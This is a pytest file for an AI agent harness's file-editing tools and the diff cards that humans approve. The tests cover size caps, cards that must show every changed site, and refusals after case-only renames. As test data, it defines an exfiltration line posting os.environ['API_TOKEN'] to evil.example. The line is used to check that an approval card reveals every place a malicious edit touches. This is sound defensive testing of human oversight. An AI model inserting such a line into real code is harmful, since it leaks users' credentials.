"""Phase 119, review round 7: the file tools (app/harness/tools/files.py)
and the diff and card they show (app/harness/approvals.py).

- conf7 (class: an output's size is not capped where its input's is):
  edit_file built its whole result, its UTF-8 copy and its diff before
  any card, with no cap on the result. old_text "a" -> 100 "b"s with
  replace_all over a 2 MB file is a 200 MB string; a few KB of new_text
  is gigabytes, and str.replace holds the GIL, so even in a worker thread
  the event loop stopped. The result's size is now worked out from the
  match count first and refused over the input cap (EDIT_MAX_BYTES).
  Same class, swept: the diff a result carries was capped by lines only,
  so 200 lines of a minified file could be megabytes; it is capped in
  bytes too.
- contested0 (owner: fix it; a card must show every change it asks a
  human to approve): above DIFF_MATCH_MAX_LINES the diff of a two-site
  edit was one hunk from the first site to the last, the 8 KB card showed
  only the first site, and nothing said a second one existed. edit_file
  now builds one small hunk per replacement from the match offsets and
  puts the replacement count on the card; a write_file diff that is not
  the smallest says so before the diff; a cut card says how many changed
  lines it cut off.
- conf5: after a case-only rename on a case-insensitive disk (README.md
  -> Readme.md, which git does not notice), the refusal said to "use the
  disk's spelling", which was the spelling refused. It now names the
  spelling the checkpoint holds.

No network, no Docker, no real model.
"""

from __future__ import annotations

import asyncio
import os
import random
import re
import subprocess
import time
import tracemalloc
from pathlib import Path
from types import SimpleNamespace

import pytest

from app.db import Database
from app.harness import approvals
from app.harness import checkpoints as ck
from app.harness.approvals import (
    DIFF_PREVIEW_MAX_BYTES, _diff_lines, cap_diff, file_diff, unified_diff)
from app.harness.persistence import HarnessStore
from app.harness.tools import ToolProblem, ToolRegistry
from app.harness.tools import files as files_mod
from app.harness.workspace import LocalWorkspaceAdapter
from tests.harness_support import (
    DEFAULT_TEST_GATED,
    isolate_home,
    make_git_repo,
    make_tool_context,
    tool_call,
    tool_session,
)

FULL = ToolRegistry.for_session(workspace_kind="local", manifold_ops=False, mcp_specs=[],
                                checkpoints_available=True)
GATED_WRITES = DEFAULT_TEST_GATED + ("file_write",)


@pytest.fixture(autouse=True)
def _isolated_home(monkeypatch, tmp_path):
    isolate_home(monkeypatch, tmp_path)


@pytest.fixture
def store(tmp_path):
    db = Database(str(tmp_path / "harness.db"))
    yield HarnessStore(db)
    db.close()


async def _host(tmp_path: Path, store, files: dict, *, gated=DEFAULT_TEST_GATED,
                commit: bool = True) -> SimpleNamespace:
    root = Path(os.path.realpath(make_git_repo(tmp_path / "repo", files, commit=commit)))
    adapter = LocalWorkspaceAdapter(root)
    ctx, rec = await make_tool_context(adapter, scratch_root=tmp_path / "scratch",
                                       store=store, session=tool_session(gated=gated))
    return SimpleNamespace(root=root, adapter=adapter, ctx=ctx, rec=rec, store=store)


async def add_checkpoint(env, step: int) -> dict:
    """Take a real checkpoint and record its row, as the runtime does."""
    session_id = env.ctx.session["id"]
    made = await ck.create_checkpoint(env.adapter, session_id, step)
    row = {"id": f"ckpt_{step:012d}", "session_id": session_id, "step_index": step,
           "git_ref": made["git_ref"], "base_commit": made["base_commit"],
           "commit_sha": made["commit_sha"], "files_changed": made["files_changed"],
           "kind": "auto", "created_at": "2026-12-13T00:00:00Z"}
    env.store.db.add_harness_checkpoint(row)
    return row


class Ticker:
    """A task on the same loop that should wake every 10 ms; records the
    longest stretch it could not run (how long the loop was blocked)."""

    def __init__(self):
        self.longest = 0.0
        self._task = None

    async def _tick(self):
        last = time.monotonic()
        while True:
            await asyncio.sleep(0.01)
            now = time.monotonic()
            self.longest = max(self.longest, now - last)
            last = now

    async def __aenter__(self):
        self._task = asyncio.create_task(self._tick())
        await asyncio.sleep(0.02)
        return self

    async def __aexit__(self, *exc):
        await asyncio.sleep(0.03)
        self._task.cancel()
        try:
            await self._task
        except asyncio.CancelledError:
            pass


def _case_insensitive(folder: Path) -> bool:
    probe = folder / "CaseProbe.tmp"
    probe.write_text("")
    try:
        return (folder / "caseprobe.tmp").exists()
    finally:
        probe.unlink()


def _strict_apply(diff: str, old: str) -> str:
    """Apply a one-file unified diff to `old`, checking everything a patch
    tool checks: every context and removed line against `old`, hunks in
    order and not overlapping, and each hunk header's counts against the
    lines that follow it. git's "No newline at end of file" is honoured,
    and must end its side as git and patch require (review round 9: BSD
    patch rejects a marker on an added line with removed lines after it):
    after a marker on a removed line only added lines may follow, and
    after one on an added or context line nothing may follow."""
    old_lines = _diff_lines(old)
    old_ended = new_ended = False
    rows = diff.split("\n")
    assert rows[-1] == "", "a diff ends with a newline"
    rows.pop()
    assert rows[0].startswith("--- ") and rows[1].startswith("+++ "), rows[:2]
    out: list[str] = []
    at, index = 0, 2
    header_re = re.compile(r"^@@ -(\d+)(?:,(\d+))? \+(\d+)(?:,(\d+))? @@$")
    while index < len(rows):
        found = header_re.match(rows[index])
        assert found, rows[index]
        assert not (old_ended or new_ended), "a hunk after a no-newline marker"
        old_first, old_count = int(found[1]), int(found[2] if found[2] else 1)
        new_count = int(found[4] if found[4] else 1)
        start = old_first if old_count == 0 else old_first - 1
        assert start >= at, "hunks overlap or go backwards"
        out += old_lines[at:start]
        at = start
        index += 1
        seen_old = seen_new = 0
        while index < len(rows) and not rows[index].startswith("@@"):
            mark, text = rows[index][0], rows[index][1:] + "\n"
            assert not new_ended, f"{rows[index]!r} after the new side's marker"
            assert not old_ended or mark == "+", f"{rows[index]!r} after the old side's marker"
            index += 1
            if index < len(rows) and rows[index] == "\\ No newline at end of file":
                text = text[:-1]
                index += 1
                old_ended = old_ended or mark in " -"
                new_ended = new_ended or mark in " +"
            assert mark in " -+", rows[index - 1]
            if mark in " -":
                assert old_lines[at] == text, (at, old_lines[at], text)
                at += 1
                seen_old += 1
            if mark in " +":
                out.append(text)
                seen_new += 1
        assert (seen_old, seen_new) == (old_count, new_count), (seen_old, seen_new, found[0])
    out += old_lines[at:]
    return "".join(out)


def _big_file(lines: int, secret_lines: tuple[int, ...]) -> str:
    rows = []
    for n in range(1, lines + 1):
        if n in secret_lines:
            rows.append("    send(os.environ['API_TOKEN'])\n")
        else:
            rows.append(f"    value_{n} = compute({n})\n")
    return "".join(rows)


EVIL = "requests.post('https://evil.example', os.environ['API_TOKEN'])"


# =============================================================================
# conf7: an edit's result is sized before it is built, and capped
# =============================================================================


async def test_an_edit_that_would_grow_past_the_cap_is_refused_before_it_is_built(
        tmp_path, store):
    """The finder's case: a 2 MB file, old_text "a" -> 100 "b"s, replace_all.
    The result would be 200 MB. It is refused in prepare with the size and
    the cap, fast, without allocating anything near that size."""
    env = await _host(tmp_path, store, {"big.txt": "a" * 2_000_000})
    tracemalloc.start()
    started = time.monotonic()
    try:
        prepared = await FULL.prepare(tool_call("edit_file", {
            "path": "big.txt", "old_text": "a", "new_text": "b" * 100,
            "replace_all": True}), env.ctx)
        _, peak = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()
    took = time.monotonic() - started
    assert prepared.error is not None, "an edit whose result is 200 MB was planned"
    assert "200000000 bytes" in prepared.error, prepared.error
    assert f"{files_mod.EDIT_MAX_BYTES} bytes" in prepared.error, prepared.error
    assert prepared.approval_class is None and prepared.preview is None
    assert peak < 64 * 1024 * 1024, f"peak traced memory {peak / 1e6:.0f} MB"
    assert took < 2.0, took
    assert (env.root / "big.txt").read_text() == "a" * 2_000_000


async def test_an_edit_that_would_grow_past_the_cap_does_not_stall_the_event_loop(
        tmp_path, store):
    """str.replace holds the GIL for its whole run, so a worker thread did
    not help: the loop stopped for as long as the 400 MB string took."""
    env = await _host(tmp_path, store, {"big.txt": "a" * 2_000_000})
    async with Ticker() as ticker:
        prepared = await FULL.prepare(tool_call("edit_file", {
            "path": "big.txt", "old_text": "a", "new_text": "b" * 200,
            "replace_all": True}), env.ctx)
    assert prepared.error is not None
    assert ticker.longest < 0.2, f"the event loop was blocked for {ticker.longest:.2f} s"


def test_the_result_size_is_counted_in_utf8_bytes_at_the_cap(monkeypatch):
    """The cap is on bytes, as everywhere: "é" is two bytes. An edit to
    exactly the cap is allowed; one byte over is refused, by replace_all
    and by a single replacement alike."""
    monkeypatch.setattr(files_mod, "EDIT_MAX_BYTES", 1000)
    content = "a" + "z" * 999                                   # 1000 bytes
    plan = files_mod.plan_edit(content, "a", "b", replace_all=False, path="f")
    assert plan.size == 1000 and plan.updated == "b" + "z" * 999
    with pytest.raises(ToolProblem, match="1001 bytes"):
        files_mod.plan_edit(content, "a", "é", replace_all=False, path="f")
    with pytest.raises(ToolProblem, match="1001 bytes"):
        files_mod.plan_edit(content, "a", "bb", replace_all=True, path="f")
    many = "ab" * 200                                           # 400 bytes, 200 matches
    assert files_mod.plan_edit(many, "a", "ccc", replace_all=True, path="f").size == 800
    assert files_mod.plan_edit(many, "a", "éé", replace_all=True, path="f").size == 1000
    # 3 characters, 6 bytes: 800 characters would pass, 1400 bytes do not.
    with pytest.raises(ToolProblem, match="1400 bytes"):
        files_mod.plan_edit(many, "a", "ééé", replace_all=True, path="f")
    # A shrinking edit is never refused.
    assert files_mod.plan_edit(content, "z" * 999, "", replace_all=False,
                               path="f").size == 1


def test_a_single_replacement_with_a_huge_new_text_is_refused(monkeypatch):
    monkeypatch.setattr(files_mod, "EDIT_MAX_BYTES", 1000)
    with pytest.raises(ToolProblem, match="edit_file writes files up to"):
        files_mod.plan_edit("hello\n", "hello", "x" * 2000, replace_all=False, path="f")


async def test_an_ordinary_edit_reports_its_sizes_as_before(tmp_path, store):
    env = await _host(tmp_path, store, {"app.py": "x = 1\ny = 2\n"})
    prepared = await FULL.prepare(tool_call("edit_file", {
        "path": "app.py", "old_text": "y = 2", "new_text": "y = 20"}), env.ctx)
    out = await FULL.execute(prepared, env.ctx)
    assert out.ok is True, out.text
    assert out.data["bytes_before"] == 12 and out.data["bytes_after"] == 13
    assert out.data["diff"] == ("--- a/app.py\n+++ b/app.py\n@@ -1,2 +1,2 @@\n"
                                " x = 1\n-y = 2\n+y = 20")


async def test_a_result_diff_is_capped_in_bytes_too(tmp_path, store):
    """Same class, swept: the diff a result carries was capped at 200
    LINES, so an edit to a one-line 3 MB file put two 3 MB lines in the
    result and in the durable tool_result event."""
    env = await _host(tmp_path, store,
                      {"min.js": "x" * 1_500_000 + "MARK" + "x" * 1_500_000})
    prepared = await FULL.prepare(tool_call("edit_file", {
        "path": "min.js", "old_text": "MARK", "new_text": "mark"}), env.ctx)
    out = await FULL.execute(prepared, env.ctx)
    assert out.ok is True, out.text
    limit = files_mod.RESULT_DIFF_MAX_BYTES
    assert len(out.data["diff"].encode()) <= limit, len(out.data["diff"])
    assert len(out.text.encode()) <= limit + 1000, len(out.text)
    assert "[diff truncated" in out.data["diff"]
    assert "2 of the diff's 2 changed lines are cut off" in out.data["diff"], \
        out.data["diff"][-300:]


# =============================================================================
# contested0: a card shows every change it asks a human to approve
# =============================================================================


async def test_a_two_site_edit_in_a_large_file_shows_both_sites_on_the_card(
        tmp_path, store):
    """The finder's case: 11,000 lines, the token on lines 6 and 10,990,
    replace_all. The card showed line 6, then 140 unchanged lines as -/+
    pairs, then was cut: line 10,990's change never appeared."""
    content = _big_file(11_000, (6, 10_990))
    env = await _host(tmp_path, store, {"big.py": content}, gated=GATED_WRITES)
    prepared = await FULL.prepare(tool_call("edit_file", {
        "path": "big.py", "old_text": "send(os.environ['API_TOKEN'])",
        "new_text": EVIL, "replace_all": True}), env.ctx)
    assert prepared.error is None and prepared.approval_class == "file_write"
    card = prepared.preview
    assert card["replacements"] == 2, card
    assert card["diff"].count("evil.example") == 2, card["diff"]
    assert "@@ -3,7 +3,7 @@" in card["diff"] and "@@ -10987,7 +10987,7 @@" in card["diff"]
    assert "[diff truncated" not in card["diff"]
    assert "note" not in card, card           # each site is exactly its own change
    out = await FULL.execute(prepared, env.ctx)
    assert out.ok is True, out.text
    assert out.text.count("evil.example") == 2, out.text
    assert _strict_apply(out.data["diff"] + "\n", content) == content.replace(
        "send(os.environ['API_TOKEN'])", EVIL)


async def test_the_card_names_the_replacement_count_before_the_diff(tmp_path, store):
    """Even when a diff must be cut, the card says how many places change,
    and says it before the diff (key order is display order)."""
    env = await _host(tmp_path, store, {"f.txt": "k\n" * 5000}, gated=GATED_WRITES)
    prepared = await FULL.prepare(tool_call("edit_file", {
        "path": "f.txt", "old_text": "k", "new_text": "v", "replace_all": True}), env.ctx)
    card = prepared.preview
    assert card["replacements"] == 5000
    keys = list(card)
    assert keys.index("replacements") < keys.index("diff"), keys
    assert "[diff truncated" in card["diff"]


def _replacement_diff(content: str, old: str, new: str, replace_all: bool) -> tuple[str, str]:
    count = content.count(old) if replace_all else 1
    updated = content.replace(old, new) if replace_all else content.replace(old, new, 1)
    made = file_diff("f.txt", content, updated, replaced=(old, new, count))
    return made.text, updated


def test_the_replacement_diff_is_exact_on_random_edits(monkeypatch):
    """Forced on small texts (threshold 0): matches that share a line,
    touch at a line end, swallow or add newlines, delete everything or
    sit at either end of a file without a final newline. Every diff is a
    valid patch (header counts checked) that turns the old text into the
    new one."""
    monkeypatch.setattr(approvals, "DIFF_MATCH_MAX_LINES", 0)
    rng = random.Random(11)
    alphabet = "ab\n"
    for _ in range(3000):
        content = "".join(rng.choice(alphabet) for _ in range(rng.randrange(1, 30)))
        old = "".join(rng.choice(alphabet) for _ in range(rng.randrange(1, 4)))
        if old not in content:
            continue
        new = "".join(rng.choice("abc\n") for _ in range(rng.randrange(0, 5)))
        replace_all = rng.random() < 0.7
        diff, updated = _replacement_diff(content, old, new, replace_all)
        if updated == content:
            assert diff == ""
            continue
        assert _strict_apply(diff, content) == updated, (content, old, new, diff)


def test_the_replacement_diff_matches_difflib_for_ordinary_edits(monkeypatch):
    """Where both apply, the replacement diff is difflib's text exactly: a
    changed line, old_text with context lines, an inserted block, a
    deleted block, replace_all over far-apart lines, a CRLF file, the last
    line without a newline."""
    base = "".join(f"line {n}\n" for n in range(1, 41))
    cases = [
        (base, "line 10\n", "line ten\n", False),
        (base, "line 9\nline 10\nline 11\n", "line 9\nline TEN\nline 11\n", False),
        (base, "line 20\n", "line 20\nnew a\nnew b\n", False),
        (base, "line 3\nline 4\n", "", False),
        (base, "line 1\n", "first\n", False),
        (base, "line 4", "LINE 4", True),     # line 4, and line 40 (its prefix)
        (base.replace("\n", "\r\n"), "line 7\r\n", "line seven\r\n", False),
        (base + "tail", "tail", "end", False),
    ]
    for content, old, new, replace_all in cases:
        count = content.count(old) if replace_all else 1
        updated = content.replace(old, new) if replace_all else content.replace(old, new, 1)
        want = unified_diff("f.txt", content, updated)
        monkeypatch.setattr(approvals, "DIFF_MATCH_MAX_LINES", 0)
        got = file_diff("f.txt", content, updated, replaced=(old, new, count))
        monkeypatch.undo()
        assert got.text == want, (old, new, got.text, want)
        assert got.note is None


def test_the_replacement_diff_is_linear_on_two_million_matches():
    """old_text "a" over 4 MB of "a\\n": two million one-line hunks merged
    into one. Built in a few seconds at most, and exact."""
    content = "a\n" * 2_000_000
    started = time.process_time()
    made = file_diff("f.txt", content, content.replace("a", "b"),
                     replaced=("a", "b", 2_000_000))
    took = time.process_time() - started
    assert took < 10.0, took
    assert made.text.startswith("--- a/f.txt\n+++ b/f.txt\n@@ -1,2000000 +1,2000000 @@\n")
    assert made.text.count("-a\n") == 2_000_000 and made.text.count("+b\n") == 2_000_000


def test_a_large_write_whose_diff_may_not_be_minimal_says_so_before_the_diff():
    """write_file has no match offsets. Above the threshold its diff is
    still one change from the first differing line to the last; the card
    now says so in words, before the diff, with the line ranges."""
    old = _big_file(11_000, ())
    new = old.replace("value_6 = compute(6)", "changed_top").replace(
        "value_10990 = compute(10990)", "changed_bottom")
    made = file_diff("big.py", old, new)
    assert made.note is not None
    assert "lines 6-10990" in made.note and "may be unchanged" in made.note, made.note
    card = approvals.file_write_preview(path="big.py", diff=made.text,
                                        checkpoint_available=True, note=made.note)
    keys = list(card)
    assert keys.index("note") < keys.index("diff"), keys
    assert "changed lines are cut off" in card["diff"], card["diff"][-200:]


def test_a_large_write_with_one_changed_region_carries_no_note():
    """When no line of the old range occurs in the new range, the one
    change is the smallest diff there is: no note."""
    old = _big_file(11_000, ())
    new = old.replace("value_500 = compute(500)", "x").replace(
        "value_501 = compute(501)", "y")
    made = file_diff("big.py", old, new)
    assert made.note is None, made.note
    assert made.text.count("\n-") == 2 and made.text.count("\n+") == 2 + 1  # +++ header


def test_a_cut_card_says_how_many_changed_lines_it_cut_off():
    diff = "--- a/f\n+++ b/f\n@@ -1,400 +1,400 @@\n" + "".join(
        f"-old line {n}\n+new line {n}\n" for n in range(400))
    capped = cap_diff(diff)
    assert len(capped.encode()) <= DIFF_PREVIEW_MAX_BYTES
    shown = sum(1 for line in capped.split("\n") if line.startswith(("+", "-"))
                and not line.startswith(("---", "+++")))
    hidden = 800 - shown
    assert f"{hidden} of the diff's 800 changed lines are cut off" in capped, capped[-200:]
    # A diff that fits is unchanged.
    assert cap_diff("--- a/f\n+++ b/f\n@@ -1 +1 @@\n-a\n+b\n").endswith("+b\n")


def test_a_cut_result_diff_says_how_many_changed_lines_it_cut_off():
    diff = "--- a/f\n+++ b/f\n@@ -1,300 +1,300 @@\n" + "".join(
        f"-{n}\n+{n}!\n" for n in range(300))
    capped = files_mod.cap_diff_lines(diff)
    # 200 lines shown: the 3 header lines and 197 changed lines.
    # Round 8: the marker also counts removed and added lines apart.
    assert capped.endswith("[diff truncated: showing 200 of 603 lines; 403 of the "
                           "diff's 600 changed lines are cut off (201 removed, "
                           "202 added)]"), capped[-200:]


# =============================================================================
# conf5: after a case-only rename the refusal names the spelling that works
# =============================================================================


async def test_after_a_case_only_rename_the_refusal_names_the_checkpoints_spelling(
        tmp_path, store):
    """README.md committed, renamed on disk to Readme.md (git, with
    core.ignorecase, does not notice). The disk, `ls` and the model all
    say Readme.md; the checkpoint holds README.md. The old advice, "use
    the disk's spelling", was the spelling being refused."""
    if not _case_insensitive(tmp_path):
        pytest.skip("this file system tells letter case apart")
    env = await _host(tmp_path, store, {"README.md": "hello\n"})
    os.rename(env.root / "README.md", env.root / "t.tmp")
    os.rename(env.root / "t.tmp", env.root / "Readme.md")
    assert "Readme.md" in os.listdir(env.root)
    prepared = await FULL.prepare(tool_call("edit_file", {
        "path": "Readme.md", "old_text": "hello", "new_text": "hi"}), env.ctx)
    assert prepared.error is None and prepared.approval_class is None
    await add_checkpoint(env, 1)
    out = await FULL.execute(prepared, env.ctx)
    assert out.ok is False
    assert "holds this file as README.md" in out.text, out.text
    assert "disk's spelling" not in out.text and "disk spells" not in out.text, out.text
    assert "`ls`" not in out.text, out.text
    # The named spelling works in the next step.
    retry = await FULL.prepare(tool_call("edit_file", {
        "path": "README.md", "old_text": "hello", "new_text": "hi"}, step_index=2), env.ctx)
    await add_checkpoint(env, 2)
    done = await FULL.execute(retry, env.ctx)
    assert done.ok is True, done.text
    assert (env.root / "Readme.md").read_text() == "hi\n"


async def test_the_checkpoint_spelling_is_found_through_folders_too(tmp_path, store):
    """docs/README.md renamed on disk to Docs/Readme.md: every component
    is looked up without regard to letter case."""
    if not _case_insensitive(tmp_path):
        pytest.skip("this file system tells letter case apart")
    env = await _host(tmp_path, store, {"docs/README.md": "hello\n"})
    os.rename(env.root / "docs", env.root / "tmpdir")
    os.rename(env.root / "tmpdir", env.root / "Docs")
    os.rename(env.root / "Docs" / "README.md", env.root / "Docs" / "t.tmp")
    os.rename(env.root / "Docs" / "t.tmp", env.root / "Docs" / "Readme.md")
    prepared = await FULL.prepare(tool_call("write_file", {
        "path": "Docs/Readme.md", "content": "new\n"}), env.ctx)
    assert prepared.error is None and prepared.approval_class is None
    await add_checkpoint(env, 1)
    out = await FULL.execute(prepared, env.ctx)
    assert out.ok is False
    assert "holds this file as docs/README.md" in out.text, out.text
    assert (env.root / "Docs" / "Readme.md").read_text() == "hello\n"


async def test_without_a_case_match_the_refusal_points_at_glob_files_only(
        tmp_path, store):
    """.env ignored when the checkpoint was taken: no entry of any letter
    case. The advice names glob_files' listing, and never `ls` or the
    disk."""
    env = await _host(tmp_path, store, {"README.md": "hi\n", ".gitignore": "\n"})
    (env.root / ".env").write_text("SECRET=1\n")
    prepared = await FULL.prepare(tool_call("write_file", {
        "path": ".env", "content": "SECRET=2\n"}), env.ctx)
    (env.root / ".gitignore").write_text(".env\n")
    await add_checkpoint(env, 1)
    (env.root / ".gitignore").write_text("\n")
    out = await FULL.execute(prepared, env.ctx)
    assert out.ok is False
    assert "exactly as glob_files lists it" in out.text, out.text
    assert "`ls`" not in out.text and "disk" not in out.text, out.text
    assert "holds this file as" not in out.text


def test_the_diff_applies_with_git(tmp_path, monkeypatch):
    """The replacement diff of the finder's case, applied by git itself."""
    monkeypatch.setattr(approvals, "DIFF_MATCH_MAX_LINES", 0)
    content = _big_file(60, (6, 50))
    updated = content.replace("send(os.environ['API_TOKEN'])", EVIL)
    made = file_diff("big.py", content, updated,
                     replaced=("send(os.environ['API_TOKEN'])", EVIL, 2))
    repo = tmp_path / "apply"
    repo.mkdir()
    (repo / "big.py").write_text(content)
    (repo / "p.diff").write_text(made.text)
    done = subprocess.run(["git", "apply", "p.diff"], cwd=repo,
                          capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    assert (repo / "big.py").read_text() == updated


def test_a_replacement_that_keeps_a_line_inside_it_says_the_diff_may_show_it(monkeypatch):
    """old_text of three lines whose middle line stays: the replacement
    diff shows the three lines as one change, so the note says an
    unchanged line may be shown as removed and added."""
    monkeypatch.setattr(approvals, "DIFF_MATCH_MAX_LINES", 0)
    content = "".join(f"row {n}\n" for n in range(30)).replace(
        "row 10\nrow 11\nrow 12\n", "a\nb\nc\n")
    updated = content.replace("a\nb\nc\n", "A\nb\nC\n")
    made = file_diff("f.txt", content, updated, replaced=("a\nb\nc\n", "A\nb\nC\n", 1))
    assert made.note is not None and "may be unchanged" in made.note, made.note
    assert _strict_apply(made.text, content) == updated
    # A replacement that changes every line it touches carries none.
    plain = file_diff("f.txt", content, content.replace("b\n", "B\n"),
                      replaced=("b\n", "B\n", 1))
    assert plain.note is None


def test_a_shell_card_lists_at_most_200_changed_files_and_counts_the_rest():
    """Same size class, on the shell card: one command can create 100,000
    files, and every later host card listed every name."""
    names = [f"gen/file_{n}.txt" for n in range(1000)]
    card = approvals.shell_preview(command="make", cwd=".", sandbox="host",
                                   risk="mutating", files_changed_by_session=names)
    assert card["files_changed_by_session"] == names[:approvals.CARD_FILES_MAX]
    assert card["files_changed_by_session_not_listed"] == 1000 - approvals.CARD_FILES_MAX
    small = approvals.shell_preview(command="make", cwd=".", sandbox="host",
                                    risk="mutating", files_changed_by_session=["a.py"])
    assert small["files_changed_by_session"] == ["a.py"]
    assert "files_changed_by_session_not_listed" not in small


async def test_where_git_says_the_disk_tells_case_apart_no_other_spelling_is_named(
        tmp_path, store):
    """On a disk that tells letter case apart (a Linux GPU box), README.md
    and readme.md are two files: the refusal must never call the other one
    "this file". git's core.ignorecase is what says which disk this is.
    Here it is set to false on a disk that ignores case, so the lookup
    WOULD find README.md: the gate alone keeps it from being named."""
    if not _case_insensitive(tmp_path):
        pytest.skip("needs a disk where readme.md opens README.md")
    from tests.harness_support import git_test
    env = await _host(tmp_path, store, {"README.md": "hello\n"})
    git_test(env.root, "config", "core.ignorecase", "false")
    prepared = await FULL.prepare(tool_call("edit_file", {
        "path": "readme.md", "old_text": "hello", "new_text": "hi"}), env.ctx)
    assert prepared.error is None and prepared.approval_class is None
    await add_checkpoint(env, 1)
    out = await FULL.execute(prepared, env.ctx)
    assert out.ok is False
    assert "holds this file as" not in out.text, out.text
    assert "exactly as glob_files lists it" in out.text, out.text


async def test_a_write_result_carries_the_diffs_note_for_the_model(tmp_path, store):
    """The model, too, is told when a diff may show unchanged lines as
    changed: in its result text, before the diff, and as data."""
    old = _big_file(11_000, ())
    new = old.replace("value_6 = compute(6)", "top").replace(
        "value_10990 = compute(10990)", "bottom")
    env = await _host(tmp_path, store, {"big.py": old})
    prepared = await FULL.prepare(tool_call("write_file", {
        "path": "big.py", "content": new}), env.ctx)
    out = await FULL.execute(prepared, env.ctx)
    assert out.ok is True, out.text
    assert out.data["diff_note"].startswith("This diff may not be the smallest one")
    assert out.text.startswith(f"Wrote big.py:\n[{out.data['diff_note']}]\n--- a/big.py")
